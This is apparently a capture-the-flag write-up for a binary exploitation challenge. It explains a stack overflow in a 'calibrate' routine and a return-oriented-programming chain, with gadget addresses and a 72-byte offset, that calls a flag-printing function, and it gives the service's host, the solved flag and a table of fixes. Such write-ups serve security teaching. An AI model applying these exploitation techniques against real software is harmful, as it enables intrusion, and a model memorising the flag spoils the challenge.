# Calibration Bay — Write-up

- **Flag:** BlackHatIndia{r3t2csu_p0p_c4ll_r0ck3t_3c3f4b48}
- **Category:** Binary exploitation / pwn (stack overflow → ret2csu-style register control)
- **Target:** ncat --ssl l-17ec093b068849eb-8080.cb917a97.tb7.in 443 (plain TCP: nc 212.2.248.41 30534)

## 1. Recon

The service is a Legacy Firmware Console. Menu option 2 provides the target binary as base64. Decoded, it is a statically linked musl x86-64 ELF, not stripped, with debug information:

~~~text
ELF 64-bit LSB executable, x86-64, statically linked, not stripped
Type: EXEC          → no PIE, fixed addresses
GNU_STACK: RW       → NX enabled (no shellcode)
~~~

The symbols point directly to the goal:

| Symbol | Address | Role |
|---|---:|---|
| treasure | 0x40117b | Prints the flag, gated on three register values |
| calibrate | 0x401449 | Reads input (the bug) |
| flag | 0x40a370 | char*, set to getenv("FLAG") |

## 2. The win condition

treasure(rdi, rsi, rdx) spills its three integer arguments to the stack and checks them:

~~~text
cmp qword [rbp-0x98], 1    ; rdi == 1?
cmp qword [rbp-0xa0], 2    ; rsi == 2?
cmp qword [rbp-0xa8], 3    ; rdx == 3?
~~~

If all three match, it prints getenv("FLAG") to file descriptor 1 and exits. Locally FLAG is unset, so it falls back to BlackHatIndia{dev_flag}. The prompt's “three specific values in three different registers” are rdi=1, rsi=2, and rdx=3.

## 3. The bug

main is a menu loop: fgets reads a choice, 1 calls calibrate(), and 2 dumps the binary. calibrate is vulnerable:

~~~asm
sub   rsp, 0x40            ; buf = rbp-0x40 (64 bytes)
lea   rsi, [rbp-0x40]
mov   edx, 0x100            ; read length = 256
mov   edi, 0
call  read                  ; read(0, buf, 256)
leave                       ; ret
~~~

The buffer is 64 bytes, but read accepts 256. The offset from the buffer to the saved return address is 0x40 + 8 = 72 bytes. read() is a raw syscall, so the payload is binary-safe and has no fgets newline or null-byte issue.

## 4. The real puzzle — setting rdx

NX is enabled and the binary is static musl, so this is pure ROP. Gadgets for the first two registers are available:

~~~text
0x401156 : pop rdi ; ret
0x401e9d : pop rsi ; ret
~~~

There is no pop rdx; ret in the binary. The only rdx-controlling gadget is a musl byte fragment:

~~~asm
0x406bea: pop rdx          ; load rdx from stack
          push -0x17e776b8
          mov  ebx, ...
          mov  eax, ebx
          pop  rbx          ; cancels the push
          ret
~~~

The push and pop rbx cancel, so the net effect is “pop rdx, then ret”. It loads rdx from the stack, leaves rdi and rsi untouched, and only clobbers rax/rbx, which treasure ignores.

## 5. The chain

Place the return address at offset 72, then use this chain:

~~~text
'A' * 72
0x401156   pop rdi ; ret      → 1
1
0x401e9d   pop rsi ; ret      → 2
2
0x406bea   pop rdx ; ret      → 3
3
0x40117b   treasure
~~~

The total payload is 128 bytes, within the 256-byte read. No stack pivot is needed: rsp remains on the real, writable stack when treasure runs.

There is one interaction detail: main reads the menu choice with buffered fgets, while calibrate uses a raw read() syscall. Sending the payload immediately after 1 followed by a newline risks fgets reading ahead and swallowing it. Send 1 and the newline, wait for the note> prompt, then send the payload separately.

~~~text
[recv] "calibration stored.
BlackHatIndia{r3t2csu_p0p_c4ll_r0ck3t_3c3f4b48}
"
~~~

## 6. Root cause and fix

| Weakness | Fix |
|---|---|
| calibrate reads 0x100 bytes into a 0x40-byte stack buffer. | Bound the read to the buffer size; compile with -fstack-protector-strong. |
| No PIE / fixed addresses make every gadget and treasure trivially addressable. | Build PIE so .text is randomized by ASLR. |
| A reachable treasure function prints the flag on a simple register predicate. | Do not ship a debug or “win” routine in the released binary. |

**Chain:** download binary → discover treasure wants rdi=1, rsi=2, rdx=3 → 256-byte read into a 64-byte buffer in calibrate (offset 72) → pop rdi / pop rsi plus the lone musl pop rdx fragment → return to treasure → flag.
